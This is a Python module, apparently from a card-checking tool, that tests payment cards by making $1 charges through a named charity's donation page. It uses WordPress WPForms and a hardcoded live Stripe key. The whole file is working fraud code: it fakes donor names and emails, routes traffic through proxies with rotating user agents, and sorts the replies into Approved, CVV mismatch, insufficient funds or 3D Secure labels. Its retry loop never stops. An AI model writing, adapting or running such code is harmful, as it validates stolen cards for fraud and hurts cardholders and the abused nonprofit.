"""
Stripe Charge 1$ Gateway using losingyourself.org
Charges $1 via losingyourself.org donation page (WordPress WPForms + Stripe)
"""

import requests
import re
import json
import random
import asyncio
import time
import os
from typing import Dict, Any
from bs4 import BeautifulSoup
from .base import BaseGateway
from .utils import validate_card_format, get_card_info, generate_random_email, generate_random_name

# HTTP Proxy configuration from Replit Secrets (single URL)
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
}

def get_random_proxy():
    """Return the configured proxy"""
    return PROXY_CONFIG

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36',
]

def get_random_user_agent():
    """Get a random User-Agent from the list"""
    return random.choice(USER_AGENTS)

def generate_stripe_id(length=36):
    """Generate Stripe-style random ID"""
    chars = 'abcdefghijklmnopqrstuvwxyz0123456789'
    return ''.join(random.choice(chars) for _ in range(length))


class StripeCharge1Gateway(BaseGateway):
    """
    Stripe Charge 1$ Gateway using losingyourself.org
    Uses Mobile Proxy
    """
    
    @property
    def name(self) -> str:
        return "Stripe Charge 1$"
    
    @property
    def code(self) -> str:
        return "stripe_charge_1"
    
    @property
    def description(self) -> str:
        return "Stripe 1$ charge via losingyourself.org donation (Mobile Proxy)"
    
    def __init__(self):
        self.stripe_key = 'pk_live_51GVCgMLeADkfRJUHds0BM5izwEAEPhzjZ7PRpwDH8PBUteVNUZ2o8oJl3ngmFupg8bdkt0ZCqlanXUDmSJiBln6700aYGX5rZ1'
        self.form_id = '5374'
        self.page_id = '5885'
    
    async def check_card(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool = False,
        retry_count: int = 0,
        max_retries: int = 3
    ) -> Dict[str, Any]:
        """
        Check card using Stripe Charge 1$ (losingyourself.org) flow
        """
        print("\n" + "=" * 60)
        print("🚀 STRIPE CHARGE 1$ GATEWAY (LOSINGYOURSELF.ORG)")
        print("=" * 60)
        
        if not validate_card_format(card_number, exp_month, exp_year, cvv):
            return {
                'status': 'Error',
                'message': 'Invalid card format',
                'response': 'Invalid card format',
                'gateway': self.code
            }
        
        try:
            card_info = get_card_info(card_number[:6])
            
            print(f"🌍 Card Country: {card_info.get('country', 'Unknown')}")
            print(f"💳 Card Brand: {card_info.get('brand', 'Unknown')}")
            print("=" * 60)
            
            first_name, last_name = generate_random_name()
            email = generate_random_email()
            
            session_id = generate_stripe_id(36)
            guid = generate_stripe_id(32)
            muid = generate_stripe_id(32)
            sid = generate_stripe_id(32)
            
            user_agent = get_random_user_agent()
            
            # Step 1: Get donation page and extract token
            print("\n[Step 1] Getting donation page...")
            print("=" * 60)
            
            headers_step1 = {
                'User-Agent': user_agent,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
            }
            
            response_step1 = requests.get(
                'https://losingyourself.org/donate/',
                headers=headers_step1,
                proxies=get_random_proxy(),
                timeout=30
            )
            
            print(f"Status Code: {response_step1.status_code}")
            
            if response_step1.status_code != 200:
                print(f"❌ Failed to get donation page: {response_step1.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "HTTP error"
                )
            
            token_match = re.search(r'token="([^"]+)"', response_step1.text)
            if not token_match:
                print("❌ Token not found in page")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Token not found"
                )
            
            token = token_match.group(1)
            print(f"✅ Token: {token[:30]}...")
            
            # Step 2: Create Payment Method in Stripe
            print("\n[Step 2] Creating Payment Method in Stripe...")
            print("=" * 60)
            print(f"Card: ****{card_number[-4:]}")
            print(f"Expiry: {exp_month}/{exp_year}")
            
            headers_step2 = {
                'User-Agent': user_agent,
                'Accept': 'application/json',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Origin': 'https://js.stripe.com',
                'Referer': 'https://js.stripe.com/',
            }
            
            stripe_data = {
                'type': 'card',
                'card[number]': card_number,
                'card[cvc]': cvv,
                'card[exp_year]': exp_year,
                'card[exp_month]': exp_month,
                'allow_redisplay': 'unspecified',
                'billing_details[address][country]': 'EG',
                'billing_details[email]': email,
                'referrer': 'https://losingyourself.org',
                'client_attribution_metadata[client_session_id]': session_id,
                'client_attribution_metadata[merchant_integration_source]': 'elements',
                'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
                'client_attribution_metadata[merchant_integration_version]': '2021',
                'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
                'client_attribution_metadata[payment_method_selection_flow]': 'automatic',
                'guid': guid,
                'muid': muid,
                'sid': sid,
                'key': self.stripe_key
            }
            
            response_step2 = requests.post(
                'https://api.stripe.com/v1/payment_methods',
                headers=headers_step2,
                data=stripe_data,
                proxies=get_random_proxy(),
                timeout=30
            )
            
            print(f"Status Code: {response_step2.status_code}")
            
            if response_step2.status_code != 200:
                print(f"❌ Failed to create payment method: {response_step2.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Stripe API error"
                )
            
            try:
                stripe_response = response_step2.json()
                payment_method_id = stripe_response.get('id')
                
                if not payment_method_id:
                    error_message = stripe_response.get('error', {}).get('message', 'Unknown error')
                    print(f"❌ Stripe error: {error_message}")
                    
                    if any(err in error_message.lower() for err in ['incorrect number', 'invalid number', 'card number is incorrect']):
                        return {
                            'status': 'Declined',
                            'message': 'Invalid card number',
                            'response': 'Invalid card number',
                            'bin_info': card_info,
                            'gateway': self.code
                        }
                    
                    return await self._retry_check(
                        card_number, exp_month, exp_year, cvv, user_id,
                        turbo_mode, retry_count, max_retries, error_message
                    )
                
                print(f"✅ Payment Method ID: {payment_method_id}")
                
            except json.JSONDecodeError:
                print("❌ Failed to parse Stripe response")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Invalid JSON response"
                )
            
            # Step 3: Submit donation form
            print("\n[Step 3] Submitting donation form...")
            print("=" * 60)
            
            start_timestamp = int(time.time() * 1000)
            await asyncio.sleep(3)
            end_timestamp = int(time.time() * 1000)
            
            boundary = '----WebKitFormBoundary' + ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ', k=16))
            
            form_data = (
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[fields][1][first]"\r\n\r\n{first_name}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[fields][1][last]"\r\n\r\n{last_name}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[fields][2]"\r\n\r\n\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[fields][3]"\r\n\r\n\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[fields][8]"\r\n\r\n1.00\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[fields][7]"\r\n\r\n$1.00\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[id]"\r\n\r\n{self.form_id}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="page_title"\r\n\r\nDonate\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="page_url"\r\n\r\nhttps://losingyourself.org/donate/\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="page_id"\r\n\r\n{self.page_id}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[post_id]"\r\n\r\n{self.page_id}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[payment_method_id]"\r\n\r\n{payment_method_id}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="wpforms[token]"\r\n\r\n{token}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="action"\r\n\r\nwpforms_submit\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="start_timestamp"\r\n\r\n{start_timestamp}\r\n'
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="end_timestamp"\r\n\r\n{end_timestamp}\r\n'
                f'--{boundary}--\r\n'
            )
            
            headers_step3 = {
                'Host': 'losingyourself.org',
                'User-Agent': user_agent,
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.5',
                'Content-Type': f'multipart/form-data; boundary={boundary}',
                'Origin': 'https://losingyourself.org',
                'Referer': 'https://losingyourself.org/donate/',
                'X-Requested-With': 'XMLHttpRequest',
                'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-origin',
            }
            
            response_step3 = requests.post(
                'https://losingyourself.org/wp-admin/admin-ajax.php',
                headers=headers_step3,
                data=form_data,
                proxies=get_random_proxy(),
                timeout=30
            )
            
            print(f"Status Code: {response_step3.status_code}")
            
            if response_step3.status_code != 200:
                print(f"❌ Failed to submit form: {response_step3.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Form submission error"
                )
            
            response_text = response_step3.text
            
            print("=" * 60)
            print("#FATHIAZZAM KEYCHECK")
            print("=" * 60)
            print(f"📋 Response: {response_text[:500]}...")
            
            # Parse response for card status
            if '"status": "succeeded"' in response_text or '"status":"succeeded"' in response_text:
                return {
                    'status': 'Approved',
                    'message': 'Charged 1$ Successfully!',
                    'response': 'Charged 1$ Successfully!',
                    'bin_info': card_info,
                    'gateway': self.code
                }
            
            elif "Your card's security code is incorrect" in response_text:
                return {
                    'status': 'CCN',
                    'message': 'CVV Mismatch',
                    'response': 'CVV Mismatch',
                    'bin_info': card_info,
                    'gateway': self.code
                }
            
            elif "Your card has insufficient funds" in response_text:
                return {
                    'status': 'CVV',
                    'message': 'Insufficient Funds',
                    'response': 'Insufficient Funds',
                    'bin_info': card_info,
                    'gateway': self.code
                }
            
            elif 'three_ds_method_url' in response_text:
                return {
                    'status': 'LIVE',
                    'message': '3D Secure Required',
                    'response': '3D Secure Required',
                    'bin_info': card_info,
                    'gateway': self.code
                }
            
            elif 'intent_confirmation_challenge' in response_text:
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Challenge required"
                )
            
            elif any(err in response_text for err in [
                'Your card number is incorrect',
                'Your card has expired',
                'expired_card',
                'Card is declined',
                'card_not_supported',
                'Your card is not supported',
                'transaction_not_allowed',
                'Your card was declined',
                'Payment Error:',
                'incorrect_number',
                'service_not_allowed',
                'do_not_honor',
                'generic_decline',
                'fraudulent',
                'invalid_request_error',
                'declined_by_network',
                'Invalid account'
            ]):
                error_msg = 'Card Declined'
                try:
                    json_response = json.loads(response_text)
                    
                    # Try to extract error from footer (HTML format)
                    footer = json_response.get('data', {}).get('errors', {}).get('general', {}).get('footer', '')
                    if footer and 'Payment Error:' in footer:
                        # Extract error message from HTML
                        error_match = re.search(r'Payment Error:\s*([^<]+)', footer)
                        if error_match:
                            error_msg = error_match.group(1).strip()
                    else:
                        # Try message field
                        error_msg = json_response.get('data', {}).get('errors', {}).get('general', {}).get('message', 'Card Declined')
                        if not error_msg or error_msg == 'Card Declined':
                            # Try field errors
                            field_errors = json_response.get('data', {}).get('errors', {}).get('field', {})
                            if isinstance(field_errors, dict) and field_errors:
                                error_msg = list(field_errors.values())[0]
                except:
                    error_msg = 'Card Declined'
                
                return {
                    'status': 'Declined',
                    'message': error_msg,
                    'response': error_msg,
                    'bin_info': card_info,
                    'gateway': self.code
                }
            
            else:
                print("❌ Unknown response - retrying...")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Unknown response"
                )
        
        except requests.exceptions.ProxyError as e:
            print(f"❌ Proxy Error: {str(e)}")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, "Proxy error"
            )
        
        except requests.exceptions.Timeout:
            print("❌ Request Timeout")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, "Timeout"
            )
        
        except requests.exceptions.RequestException as e:
            print(f"❌ Request Error: {str(e)}")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, f"Request error: {str(e)}"
            )
        
        except Exception as e:
            print(f"❌ Unexpected Error: {str(e)}")
            import traceback
            traceback.print_exc()
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, f"Unexpected error: {str(e)}"
            )
    
    async def _retry_check(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool,
        retry_count: int,
        max_retries: int,
        error_reason: str
    ) -> Dict[str, Any]:
        """Infinite retry logic"""
        retry_count += 1
        print(f"🔄 Retrying... (Attempt #{retry_count}) - Reason: {error_reason}")
        await asyncio.sleep(2)
        
        return await self.check_card(
            card_number=card_number,
            exp_month=exp_month,
            exp_year=exp_year,
            cvv=cvv,
            user_id=user_id,
            turbo_mode=turbo_mode,
            retry_count=retry_count,
            max_retries=max_retries
        )
